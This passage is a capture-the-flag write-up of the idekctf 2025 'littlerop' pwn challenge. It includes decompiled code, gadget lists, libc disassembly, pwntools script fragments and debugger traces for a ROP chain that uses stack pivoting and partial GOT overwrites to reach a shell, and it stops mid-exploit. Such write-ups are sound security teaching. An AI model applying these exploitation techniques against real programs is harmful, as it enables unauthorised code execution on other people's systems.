# littlerop

idekctf 2025 (pwn, 27 solves, 362 points)

## attachments

[`chall`](./assets/littlerop/chall)
[`Dockerfile`](./assets/littlerop/Dockerfile)

```
> file chall
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=31bec2bd00a1d2b4801ec99518217ec0bb7c6caa, for GNU/Linux 3.2.0, not stripped
> checksec --file=chall
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols       FORTIFY   Fortified   Fortifiable FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   40 Symbols    No        0           1           chall

> file Dockerfile
Dockerfile: ASCII text
> cat Dockerfile
FROM ubuntu:22.04@sha256:1ec65b2719518e27d4d25f104d93f9fac60dc437f81452302406825c46fcc9cb

RUN apt update && apt install -y socat

RUN /usr/sbin/useradd --no-create-home -u 1001 user

COPY flag.txt /
COPY chall /home/user/chall

CMD ["socat", "TCP-LISTEN:1337,reuseaddr,fork", "EXEC:\"/home/user/chall\""]
```

From the title, we can guess it's a return-oriented programming challenge. If we open up the binary, it seems pretty small, so hopefully this should be pretty easy...

## note

The intended solution for this was `ret2dlresolve`. I'll still show my method though, just in case the techniques come in useful.

## decompiling

```c
00401156  int64_t setup()

00401156  {
0040116d      setbuf(stdin, nullptr);
00401181      setbuf(stdout, nullptr);
0040119c      return setbuf(stderr, nullptr);
0040118d  }


0040119d  ssize_t vuln()

0040119d  {
004011c1      void buf;
004011c1      return read(0, &buf, 0x30);
004011ad  }


004011c2  int32_t main(int32_t argc, char** argv, char** envp)

004011c2  {
004011cf      setup();
004011d9      vuln();
004011e4      return 0;
004011e4  }
```

We don't have much of an attack surface here: we can read 0x30 bytes once. Looking at the disassembly of `vuln`, we get:

```
0040119d  ssize_t vuln()

0040119d  f30f1efa           endbr64 
004011a1  55                 push    rbp {__saved_rbp}
004011a2  4889e5             mov     rbp, rsp {__saved_rbp}
004011a5  4883ec20           sub     rsp, 0x20
004011a9  488d45e0           lea     rax, [rbp-0x20 {buf}]
004011ad  ba30000000         mov     edx, 0x30
004011b2  4889c6             mov     rsi, rax {buf}
004011b5  bf00000000         mov     edi, 0x0
004011ba  e8a1feffff         call    read
004011bf  90                 nop     
004011c0  c9                 leave    {__saved_rbp}
004011c1  c3                 retn     {__return_addr}
```

which shows that we get a buffer overwrite by 0x10 bytes. If we think about a standard buffer overflow, this is enough to overwrite the frame pointer, and give us... one gadget.

## gadgets

```
(env) daniel@tripledelete ~/D/c/idek-2025/littlerop > ROPgadget --binary=chall --multibr
Gadgets information
============================================================
0x00000000004010cb : add bh, bh ; loopne 0x401135 ; nop ; ret
0x000000000040109c : add byte ptr [rax], al ; add byte ptr [rax], al ; endbr64 ; ret
0x00000000004011df : add byte ptr [rax], al ; add byte ptr [rax], al ; pop rbp ; ret
0x0000000000401036 : add byte ptr [rax], al ; add dl, dh ; jmp 0x401020
0x000000000040113a : add byte ptr [rax], al ; add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x00000000004011b8 : add byte ptr [rax], al ; call 0x401060 ; nop ; leave ; ret
0x000000000040109e : add byte ptr [rax], al ; endbr64 ; ret
0x00000000004011e1 : add byte ptr [rax], al ; pop rbp ; ret
0x000000000040100d : add byte ptr [rax], al ; test rax, rax ; je 0x401016 ; call rax
0x000000000040113b : add byte ptr [rcx], al ; pop rbp ; ret
0x00000000004010ca : add dil, dil ; loopne 0x401135 ; nop ; ret
0x0000000000401038 : add dl, dh ; jmp 0x401020
0x000000000040113c : add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x0000000000401137 : add eax, 0x2f2b ; add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x0000000000401017 : add esp, 8 ; ret
0x0000000000401016 : add rsp, 8 ; ret
0x0000000000401195 : call 0x401050 ; nop ; pop rbp ; ret
0x00000000004011ba : call 0x401060 ; nop ; leave ; ret
0x0000000000401199 : call qword ptr [rax + 0xff3c35d]
0x00000000004011be : call qword ptr [rax + 0xff3c3c9]
0x000000000040103e : call qword ptr [rax - 0x5e1f00d]
0x0000000000401014 : call rax
0x0000000000401014 : call rax ; add rsp, 8 ; ret
0x0000000000401153 : cli ; jmp 0x4010e0
0x00000000004010a3 : cli ; ret
0x00000000004011eb : cli ; sub rsp, 8 ; add rsp, 8 ; ret
0x00000000004010c8 : cmp byte ptr [rax + 0x40], al ; add bh, bh ; loopne 0x401135 ; nop ; ret
0x0000000000401150 : endbr64 ; jmp 0x4010e0
0x00000000004010a0 : endbr64 ; ret
0x0000000000401012 : je 0x401016 ; call rax
0x0000000000401012 : je 0x401016 ; call rax ; add rsp, 8 ; ret
0x00000000004010c5 : je 0x4010d0 ; mov edi, 0x404038 ; jmp rax
0x0000000000401107 : je 0x401110 ; mov edi, 0x404038 ; jmp rax
0x0000000000401107 : je 0x401110 ; mov edi, 0x404038 ; jmp rax ; ret
0x000000000040103a : jmp 0x401020
0x0000000000401154 : jmp 0x4010e0
0x0000000000401161 : jmp 0x401191
0x000000000040100b : jmp 0x4840103f
0x000000000040100b : jmp 0x4840103f ; test eax, eax ; je 0x401016 ; call rax
0x00000000004010cc : jmp rax
0x00000000004010cc : jmp rax ; nop ; ret
0x000000000040110e : jmp rax ; ret
0x00000000004011c0 : leave ; ret
0x00000000004010cd : loopne 0x401135 ; nop ; ret
0x0000000000401136 : mov byte ptr [rip + 0x2f2b], 1 ; pop rbp ; ret
0x00000000004011de : mov eax, 0 ; pop rbp ; ret
0x00000000004010c7 : mov edi, 0x404038 ; jmp rax
0x00000000004010c7 : mov edi, 0x404038 ; jmp rax ; nop ; ret
0x0000000000401109 : mov edi, 0x404038 ; jmp rax ; ret
0x0000000000401193 : mov edi, eax ; call 0x401050 ; nop ; pop rbp ; ret
0x00000000004011bf : nop ; leave ; ret
0x000000000040119a : nop ; pop rbp ; ret
0x00000000004010cf : nop ; ret
0x000000000040114c : nop dword ptr [rax] ; endbr64 ; jmp 0x4010e0
0x00000000004010c6 : or dword ptr [rdi + 0x404038], edi ; jmp rax
0x000000000040113d : pop rbp ; ret
0x000000000040101a : ret
0x000000000040108b : ret 0x4011
0x0000000000401182 : retf 0xfffe
0x0000000000401011 : sal byte ptr [rdx + rax - 1], 0xd0 ; add rsp, 8 ; ret
0x0000000000401138 : sub ebp, dword ptr [rdi] ; add byte ptr [rax], al ; add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x00000000004011ed : sub esp, 8 ; add rsp, 8 ; ret
0x00000000004011ec : sub rsp, 8 ; add rsp, 8 ; ret
0x0000000000401010 : test eax, eax ; je 0x401016 ; call rax
0x00000000004010c3 : test eax, eax ; je 0x4010d0 ; mov edi, 0x404038 ; jmp rax
0x0000000000401105 : test eax, eax ; je 0x401110 ; mov edi, 0x404038 ; jmp rax
0x000000000040100f : test rax, rax ; je 0x401016 ; call rax

Unique gadgets found: 67
```

For a simple ROP attack, we'd expect we'd have `rdi` control and a way to return to `system`. However, we notice that `system` isn't used or linked by the binary, so we can't just
jump to a PLT entry with `system`. This makes it a bit harder... we have to find a way to also bypass `libc` ASLR.

## the approach

The first thing I noticed with this binary was the Dockerfile. Usually, the Dockerfile specifies latest Ubuntu, or sometimes a specific version. However, this Dockerfile used a very
specific commit. Combining this with the lack of useful gadgets in the binary means we probably need to look at the `libc.so.6`. By spinning up a Docker container with the exact same
image, I was able to copy out the `libc.so.6` and `ld-linux-x86-64.so.2` files which were linked against by the binary. `pwninit` took care of the rest, giving me a `chall_patched`
binary which would behave the same way as the target.

However, there's one big thing stopping us from just jumping into `libc`: we don't know where it is, due to ASLR. However, there's something that could save us: ASLR isn't applied
at the granularity of one byte: it's applied at the granularity of one page. Thus, we know that the lower 12 bits of the address will always be consistent. Thus, we can try to look
for gadgets which share all but the lower byte with a function we've already loaded. (Why not handle the second byte? We could, but we don't know the upper four bits, so that'd lead
to having to guess at 1/16 odds. Let's avoid that for now).

This binary has two functions: `setbuf` and `read`. Since we don't have any good read ROP gadgets, we'll likely have to modify the data in the GOT at runtime. Luckily for us, we only
have partial RELRO, so we're still able to read and write to the GOT. The intuitive choice is to replace `setbuf`: we'll still be able to keep `read` in case we want to read anything
again later. However, we'll check around both for any useful gadgets.

One approach that helped me a lot here was breaking the overall attack strategy into steps. I don't know how I'm going to get to the point where I can write to the GOT, but *if* I
have that capability, *then* I can read a single byte into the low byte of an address, and create a gadget in `libc`'s address space which I might be able to use.

To understand what sort of gadget we might want to look for, though, let's take a look back at the list of gadgets. I've selected some of the "interesting" gadgets below:

```
0x00000000004011c0 : leave ; ret
0x000000000040113c : add dword ptr [rbp - 0x3d], ebx ; nop ; ret
```

The first gadget is a simple stack pivoting gadget. We'll definitely have to use that, since we only have room to call one gadget in our buffer overflow right now.

The next gadget is what I felt was the most interesting gadget to look at. Let's analyze it in a bit more detail:

```
0x000000000040113c : add dword ptr [rbp - 0x3d], ebx ; nop ; ret
```

This gadget gives us arbitrary...-ish write! As long as we can put a target address in `rbp` and a target value in `ebx`, we'll be able to add that value to whatever is at the memory
at `[rbp - 0x3d]`. At first, this seems worse than an arbitrary write gadget, since we have to carefully calculate what we want to write. However, this gadget is **perfect** for ASLR!
Since we know code locations in `libc` must stay at the same relative offset regardless of ASLR, we can use this to add an offset to a `libc` address (maybe in the GOT?) which allows
us to calculate the address of somewhere else in `libc` without having to load, add ourselves, and store!

With this gadget, we have a few prerequisites we'll have to meet:

1. We need `rbp` control. That's easy with `leave ; ret` at our disposal
2. We need `rbx` control. Unfortunately, there's no gadgets in our binary which have `rbx` at all.

Okay, we've practically exhausted everything in the binary for now. Let's take a look at `libc`. We'll start by looking at `setbuf`, since hopefully we'll be able to find something
there first. `setbuf` is at `0x87fe0`, so we'll disassemble `0x87f00` to `0x87fff`:

```asm
00087f00  e82b930000         call    __lll_lock_wait_private
00087f05  e977ffffff         jmp     0x87e81


00087f0a  int64_t sub_87f0a(int32_t* arg1 @ rbp) __noreturn

00087f0a  f30f1efa           endbr64 
00087f0e  4989c4             mov     r12, rax
00087f11  e9f317faff         jmp     __GI__IO_putc.cold
{ Does not return }

00087f16                    66 2e 0f 1f 84 00 00 00 00 00        f.........

00087f20  uint64_t rewind(int32_t* arg1)

00087f20  f30f1efa           endbr64 
00087f24  55                 push    rbp {__saved_rbp}
00087f25  53                 push    rbx {__saved_rbx}
00087f26  4889fb             mov     rbx, rdi
00087f29  4883ec08           sub     rsp, 0x8
00087f2d  8b07               mov     eax, dword [rdi]
00087f2f  2500800000         and     eax, 0x8000
00087f34  7530               jne     0x87f66

00087f36  64488b2c25100000…  mov     rbp, qword [fs:0x10]
00087f3f  488bbf88000000     mov     rdi, qword [rdi+0x88]
00087f46  48396f08           cmp     qword [rdi+0x8], rbp
00087f4a  7416               je      0x87f62

00087f4c  ba01000000         mov     edx, 0x1
00087f51  f00fb117           lock cmpxchg dword [rdi], edx  {0x1}
00087f55  7569               jne     0x87fc0

00087f57  488bbb88000000     mov     rdi, qword [rbx+0x88]
00087f5e  48896f08           mov     qword [rdi+0x8], rbp

00087f62  83470401           add     dword [rdi+0x4], 0x1

00087f66  b903000000         mov     ecx, 0x3
00087f6b  31d2               xor     edx, edx  {0x0}
00087f6d  31f6               xor     esi, esi  {0x0}
00087f6f  4889df             mov     rdi, rbx
00087f72  e87990ffff         call    _IO_seekoff_unlocked
00087f77  8b03               mov     eax, dword [rbx]
00087f79  89c2               mov     edx, eax
00087f7b  83e2cf             and     edx, 0xffffffcf
00087f7e  8913               mov     dword [rbx], edx
00087f80  f6c480             test    ah, 0x80
00087f83  7521               jne     0x87fa6

00087f85  488bbb88000000     mov     rdi, qword [rbx+0x88]
00087f8c  8b4704             mov     eax, dword [rdi+0x4]
00087f8f  83e801             sub     eax, 0x1
00087f92  894704             mov     dword [rdi+0x4], eax
00087f95  750f               jne     0x87fa6

00087f97  48c7470800000000   mov     qword [rdi+0x8], 0x0
00087f9f  8707               xchg    dword [rdi], eax
00087fa1  83f801             cmp     eax, 0x1
00087fa4  7f0a               jg      0x87fb0

00087fa6  4883c408           add     rsp, 0x8
00087faa  5b                 pop     rbx {__saved_rbx}
00087fab  5d                 pop     rbp {__saved_rbp}
00087fac  c3                 retn     {__return_addr}

00087fad                                         0f 1f 00               ...

00087fb0  4883c408           add     rsp, 0x8
00087fb4  5b                 pop     rbx {__saved_rbx}
00087fb5  5d                 pop     rbp {__saved_rbp}
00087fb6  e945930000         jmp     __lll_lock_wake_private

00087fbb                                   0f 1f 44 00 00             ..D..

00087fc0  e86b920000         call    __lll_lock_wait_private
00087fc5  eb90               jmp     0x87f57


00087fc7  int64_t sub_87fc7(int32_t* arg1 @ rbx) __noreturn

00087fc7  f30f1efa           endbr64 
00087fcb  4889c5             mov     rbp, rax
00087fce  e96d17faff         jmp     __GI_rewind.cold
{ Does not return }

00087fd3           66 2e 0f 1f 84 00 00 00 00 00 0f 1f 00     f............

00087fe0  int64_t setbuf(int32_t* arg1, int64_t arg2)

00087fe0  f30f1efa           endbr64 
00087fe4  ba00200000         mov     edx, 0x2000
00087fe9  e9d294ffff         jmp     _IO_setbuffer

00087fee                                            66 90                f.

00087ff0  int64_t setlinebuf(int32_t* arg1)

00087ff0  f30f1efa           endbr64 
00087ff4  31c9               xor     ecx, ecx  {0x0}
00087ff6  ba01000000         mov     edx, 0x1
00087ffb  31f6               xor     esi, esi  {0x0}
00087ffd  e9ee95ffff         jmp     _IO_setvbuf
```

One thing immediately jumps out to us:

```asm
00087faa  5b                 pop     rbx {__saved_rbx}
00087fab  5d                 pop     rbp {__saved_rbp}
00087fac  c3                 retn     {__return_addr}
```

This is a beautiful ROP gadget! Not only does it solve `rbx` control, but it gives us one last say in what `rbp` will be, meaning we can chain this with our previous gadget,
`add dword ptr [rbp - 0x3d], ebx ; nop ; ret`, for an arbitrary write.

So, the steps we'll need to take are:

1. Pivot the stack back into the original buffer.
2. Point the frame buffer at the GOT entry for `setbuf`
3. Call `read` again, and read `0xaa` into the low byte of `setbuf`'s GOT entry, giving us a valid pointer to `pop rbx ; pop rbp ; retn`.
4. Call `setbuf` as a gadget, which will actually redirect us to the real gadget. Provide `rbx` and `rbp` as values.
5. Use this to redirect `setbuf` or `read` to `system`.
6. Get `rdi` control???
7. Call `system`.

## controlling rdi

Once we have control over `rbx` and `rbp`, we actually have a really neat method of getting `rdi` control: we can just find any `pop rdi` gadget in `libc`, and use our existing
gadget to point one of our `libc` functions at it. We can quickly find one of these with ROPgadget:

```
> ROPgadget --binary=libc.so.6 --multibr | grep ': pop rdi ; ret$'
0x000000000002a3e5 : pop rdi ; ret
```

So, our exploit plan is:

1. Pivot the stack back into the original buffer.
2. Point the frame buffer at the GOT entry for `setbuf`
3. Call `read` again, and read `0xaa` into the low byte of `setbuf`'s GOT entry, giving us a valid pointer to `pop rbx ; pop rbp ; retn`.
4. Call `setbuf` as a gadget, which will actually redirect us to the real gadget. Provide `rbx` and `rbp` as values.
5. Use this to redirect `setbuf` or `read` to `pop rdi ; ret`.
6. Pop `rdi`
7. Redirect `setbuf` or `read` again to `system`.
8. Call `system` with `rdi = "/bin/sh\x00"`

## no first draft survives the planning phase

Since we're doing a stack pivot, we should know how far back we want to go. We'll need one gadget for the `read` in step 3 (assuming everything is perfect), one for calling `setbuf`,
two slots for `rbx` and `rbp`, one for calling `pop rdi`, one slot for calling `setbuf` again, two slots for `rbx` and `rbp`, and one slot for calling `system`, as a **lower bound**. This is nine slots! However, our entire buffer is only `0x20` bytes (plus frame pointer and first pivot gadget), meaning we only have space for four slots.

After thinking about it a bit, there's no way we'll be able to fit our ROP chain into four slots, regardless of how hard we try. Additionally, stack ASLR means we can't necessarily
guarantee a fixed buffer address. So, can we make a different, larger buffer which we can control?

## breaking ground

`pwninit` sets up a basic `pwntools` script for us; let's use that as a starting point and add in some useful pointers.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']

exe_rop = ROP(exe)
libc_rop = ROP(libc)
vuln = exe.symbols['vuln']
pivot = exe_rop.leave

def conn():
    r = gdb.debug([exe.path], """
b *0x4011c1
c
""")
    return r

def main():
    r = conn()

    if True:
        rbp = ???
        rip = ???
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    r.interactive()
```

Here, we'll set up `ROP` objects for both our executable and `libc` (since we'll be using gadgets from both). We then grab the address of `vuln()` as well as our `leave ; ret` gadget.
Next, we want to find a way to write into another buffer by re-calling into `read`. If we look at the assembly for `vuln()`:

```
0040119d  ssize_t vuln()

0040119d  f30f1efa           endbr64 
004011a1  55                 push    rbp {__saved_rbp}          <- [1]
004011a2  4889e5             mov     rbp, rsp {__saved_rbp}
004011a5  4883ec20           sub     rsp, 0x20
004011a9  488d45e0           lea     rax, [rbp-0x20 {buf}]      <- [2]
004011ad  ba30000000         mov     edx, 0x30
004011b2  4889c6             mov     rsi, rax {buf}
004011b5  bf00000000         mov     edi, 0x0
004011ba  e8a1feffff         call    read
004011bf  90                 nop     
004011c0  c9                 leave    {__saved_rbp}
004011c1  c3                 retn     {__return_addr}
```

There's a few interesting places which we can enter, which I've marked:

- 1 (`vuln`): This is our normal entrypoint to `vuln()`. This creates a buffer at a location based on `rsp`, and writes to it.
- 2 (`vuln+12`): This bypasses all `rsp`-related instructions, meaning that we can create a buffer directly based on `rbp`'s value as we enter. This seems useful for us, since we don't
  have to juggle the values of `rsp` and `rbp`, and can just focus on `rbp`.

Next, we'll need to figure out where to place our buffer. My favorite place when PIE is off and only partial RELRO is enabled is in the `0x404000 - 0x404fff` page.

```
pwndbg> vmmap
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
             Start                End Perm     Size Offset File (set vmmap-prefer-relpaths on)
          0x3fe000           0x3ff000 rw-p     1000      0 chall_patched
          0x400000           0x401000 r--p     1000   2000 chall_patched
          0x401000           0x402000 r-xp     1000   3000 chall_patched
          0x402000           0x403000 r--p     1000   4000 chall_patched
          0x403000           0x404000 r--p     1000   4000 chall_patched
          0x404000           0x405000 rw-p     1000   5000 chall_patched    [ here! ]
```

This page contains the GOT entries, and is thus `r+w` to allow the linker to update this at runtime. Additionally, this page is relatively lightly used, since it only contains
GOT entries, some data for streams, and extern symbols. Thus, if we use an address such as `0x404800`, we'll be able to read and write memory unbothered!

Finally, we need to find a way to actually pivot into a buffer that we control. If we used a traditional stack pivoting gadget, we won't be able to find our buffer, as stack ASLR
randomizes that address each run. Instead, we can re-enter into `vuln` through the second entrypoint (at `vuln+12`), which allows us to write based on a `rbp` we just set from our
first pass through `vuln`. From here, we'll have `0x20` bytes of arbitrary data that we control, as well as another chance to set `rbp` and `rip`. To execute this, we'll set our first
`rbp` to be the address of the buffer we want to write to, plus `0x20` since we calculate the buffer to write to as `[rbp-0x20]`. Then, we'll return to `vuln+12`, re-entering `vuln`.

```python
new_buffer = 0x404800

...

    if True:
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))
```

Let's start with this, and inspect how the state looks after the `read` call (which is the `b *0x4011c1` set earlier in gdbscript).

```
Breakpoint 1, 0x00000000004011c1 in vuln ()
------- tip of the day (disable with set show-tips off) -------
stepuntilasm <assembly-instruction [operands]> steps program forward until matching instruction occures
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x779219d147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x7ffd372ff160 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaa H@'
 R8   0x779219e1bf10 (initial+16) ◂— 4
 R9   0x779219ebe040 ◂— endbr64
 R10  0x779219c065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffd372ff2a8 —▸ 0x7ffd372ffac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x779219ef2040 (_rtld_global) —▸ 0x779219ef32e0 ◂— 0
 RBP  0x404820 ◂— 0
 RSP  0x7ffd372ff188 —▸ 0x4011a9 (vuln+12) ◂— lea rax, [rbp - 0x20]
 RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
 ► 0x4011c1 <vuln+36>    ret                                <vuln+12>
    ↓
   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]     RAX => 0x404800 ◂— 0
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404800 ◂— 0
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
   0x4011ba <vuln+29>    call   read@plt                    <read@plt>

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <vuln+12>
    ↓
   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x7ffd372ff188 —▸ 0x4011a9 (vuln+12) ◂— lea rax, [rbp - 0x20]
01:0008│     0x7ffd372ff190 ◂— 1
02:0010│     0x7ffd372ff198 —▸ 0x779219c29d90 (__libc_start_call_main+128) ◂— mov edi, eax
03:0018│     0x7ffd372ff1a0 ◂— 0
04:0020│     0x7ffd372ff1a8 —▸ 0x4011c2 (main) ◂— endbr64
05:0028│     0x7ffd372ff1b0 ◂— 0x100000000
06:0030│     0x7ffd372ff1b8 —▸ 0x7ffd372ff2a8 —▸ 0x7ffd372ffac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
07:0038│     0x7ffd372ff1c0 ◂— 0
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1         0x4011a9 vuln+12
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Here, we've just finished up calling `vuln`. `rbp` now points to `new_buffer + 0x20`, and our return address to `vuln+12` is on top of the stack. We'll step forward a few times
to just before the `read` call.

```
pwndbg>
0x00000000004011ba in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x404800 ◂— 0
 RBX  0
 RCX  0x779219d147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404800 ◂— 0
 R8   0x779219e1bf10 (initial+16) ◂— 4
 R9   0x779219ebe040 ◂— endbr64
 R10  0x779219c065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffd372ff2a8 —▸ 0x7ffd372ffac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x779219ef2040 (_rtld_global) —▸ 0x779219ef32e0 ◂— 0
 RBP  0x404820 ◂— 0
 RSP  0x7ffd372ff190 ◂— 1
*RIP  0x4011ba (vuln+29) ◂— call read@plt
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
b+ 0x4011c1 <vuln+36>    ret

   0x4011a9 <vuln+12>    lea    rax, [rbp - 0x20]     RAX => 0x404800 ◂— 0
   0x4011ad <vuln+16>    mov    edx, 0x30             EDX => 0x30
   0x4011b2 <vuln+21>    mov    rsi, rax              RSI => 0x404800 ◂— 0
   0x4011b5 <vuln+24>    mov    edi, 0                EDI => 0
 ► 0x4011ba <vuln+29>    call   read@plt                    <read@plt>
        fd: 0 (pipe:[263427308])
        buf: 0x404800 ◂— 0
        nbytes: 0x30

   0x4011bf <vuln+34>    nop
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret

   0x4011c2 <main>       endbr64
   0x4011c6 <main+4>     push   rbp
────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x7ffd372ff190 ◂— 1
01:0008│     0x7ffd372ff198 —▸ 0x779219c29d90 (__libc_start_call_main+128) ◂— mov edi, eax
02:0010│     0x7ffd372ff1a0 ◂— 0
03:0018│     0x7ffd372ff1a8 —▸ 0x4011c2 (main) ◂— endbr64
04:0020│     0x7ffd372ff1b0 ◂— 0x100000000
05:0028│     0x7ffd372ff1b8 —▸ 0x7ffd372ff2a8 —▸ 0x7ffd372ffac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
06:0030│     0x7ffd372ff1c0 ◂— 0
07:0038│     0x7ffd372ff1c8 ◂— 0x662f8328781a795b
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011ba vuln+29
   1              0x0 None
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

We've set this up perfectly! We now have a 0x30 byte write to `0x404800`. However, we know the last `0x10` bytes must be `rbp` and a return address, so we only have `0x20` bytes.
However, the key advantage here is that we've now made a buffer at an address we know and control!

Our next goal is to expand the amount of contiguous memory which we control. The most intuitive approach is to re-enter `read` again. To do this, we'll need a ROP chain within the
new buffer at `0x404800`. As we're leaving our second call to `read`, we'll have to pivot the stack to that address. Let's set this up with some dummy data:

```
    if True:
        # First read: set `rbp-0x20` to `new_buffer` and re-enter read
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer
        rip = pivot
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))
```

If we follow execution through the second read call and into the pivoting gadget, we'll eventually end up at:

```
pwndbg> si

Breakpoint 1, 0x00000000004011c1 in vuln ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────
 RAX  0x30
 RBX  0
 RCX  0x79233c7147e2 (read+18) ◂— cmp rax, -0x1000 /* 'H=' */
 RDX  0x30
 RDI  0
 RSI  0x404800 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaa'
 R8   0x79233c81bf10 (initial+16) ◂— 4
 R9   0x79233c915040 ◂— endbr64
 R10  0x79233c6065e8 ◂— 0xf001200001a64
 R11  0x246
 R12  0x7ffec117e108 —▸ 0x7ffec117fac0 ◂— '/home/daniel/Desktop/ctf-2025/idek-2025/littlerop-wu/chall_patched'
 R13  0x4011c2 (main) ◂— endbr64
 R14  0x403e18 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x79233c949040 (_rtld_global) —▸ 0x79233c94a2e0 ◂— 0
*RBP  0x6161616261616161 ('aaaabaaa')
*RSP  0x404808 ◂— 'caaadaaaeaaafaaagaaahaaa'
*RIP  0x4011c1 (vuln+36) ◂— ret
───────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <0x6161616461616163>
    ↓
   0x4011c0 <vuln+35>    leave
b+ 0x4011c1 <vuln+36>    ret                                <0x6161616461616163>
    ↓
   0x4011c0 <vuln+35>    leave
 ► 0x4011c1 <vuln+36>    ret                                <0x6161616461616163>
    ↓


────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────
00:0000│ rsp 0x404808 ◂— 'caaadaaaeaaafaaagaaahaaa'
01:0008│     0x404810 ◂— 'eaaafaaagaaahaaa'
02:0010│     0x404818 ◂— 'gaaahaaa'
03:0018│     0x404820 —▸ 0x404800 ◂— 'aaaabaaacaaadaaaeaaafaaagaaahaaa'
04:0020│     0x404828 —▸ 0x4011c0 (vuln+35) ◂— leave
05:0028│     0x404830 ◂— 0
... ↓        2 skipped
──────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────
 ► 0         0x4011c1 vuln+36
   1 0x6161616461616163 None
   2 0x6161616661616165 None
   3 0x6161616861616167 None
   4         0x404800 None
   5         0x4011c0 vuln+35
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

Here, we see that we've successfully pivoted the stack: `rbp` now points to the first entry of the new buffer, and `rsp` points to the second entry. This gives us full control!

## infinite buffer duplication glitch

Now, we have a `0x20` byte buffer at `0x404800` which we fully control. Now, we need to find a way to read more memory. Luckily, we just did this! We can repeat the approach above, but
with our new chain: we'll point `rbp` at `0x404900 + 0x20`, and then return to `vuln+12`. This will then give us 0x20 bytes at `0x404900` which we control.

But wait, we're using our `0x20` byte buffer to... write another `0x20` byte buffer. There's no profit! Unless... we're not spending all of our 0x20 bytes?

Let's take a look at what we have if we try this setup:

```
newer_buffer = 0x404900

...

    if True:
        # First read: set `rbp-0x20` to `new_buffer` and re-enter read
        rbp = new_buffer + 0x20
        rip = vuln + 12
        r.send(cyclic(0x20) + p64(rbp) + p64(rip))

    if True:
        # Second read: write our initial chain into `new_buffer` and pivot the stack there
        rbp = new_buffer
        rip = pivot

        # Third read: set `rbp-0x20` to `newer_buffer` and re-enter read
        chain = p64(newer_buffer + 0x20) + p64(vuln + 12)
